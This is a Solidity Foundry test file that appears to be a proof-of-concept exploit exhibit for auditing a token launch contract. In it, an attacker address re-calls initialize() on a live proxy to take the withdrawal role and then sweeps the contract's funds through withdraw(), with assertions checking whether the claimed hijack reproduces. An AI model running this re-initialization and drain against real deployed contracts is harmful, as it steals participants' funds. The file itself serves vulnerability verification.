// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Protocol already deployed & initialized by setUp() (admin/owner = address(this)).
        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(launch));
        _victim(testWithdrawalAddress);
        _measureToken(address(currency));

        // Give the launch contract a withdrawable balance via a real participation,
        // so a successful hijacked withdraw would actually move funds.
        _setupGroupAndParticipate();

        // 1) Front-run style: attacker calls initialize() on the live proxy to
        //    bind WITHDRAWAL_ROLE + withdrawalAddress to attacker.
        Launch.Init memory initData; // placeholder to keep stack shallow (unused)
        initData; // silence
        bytes memory data = abi.encodeWithSelector(
            Launch.initialize.selector, attacker, testLaunchId, attacker, uint8(18)
        );
        vm.startPrank(attacker);
        bool ok = _bypass("attacker re-initializes proxy to seize WITHDRAWAL_ROLE", address(launch), data);
        assertTrue(ok, "initialize hijack failed");
        vm.stopPrank();

        // 2) If hijack worked, attacker sweeps funds via withdraw().
        vm.startPrank(attacker);
        (bool okW,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), type(uint256).max)
        );
        vm.stopPrank();
        assertTrue(okW, "withdraw failed");
        assertGt(
            currency.balanceOf(attacker),
            0,
            "attacker gained no funds: hardcoded/front-run withdrawal address claim not reproducible"
        );
    }

    function _setupGroupAndParticipate() private {
        _setupLaunchGroup();
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory signature = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(
            address(launch), _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();
    }
}
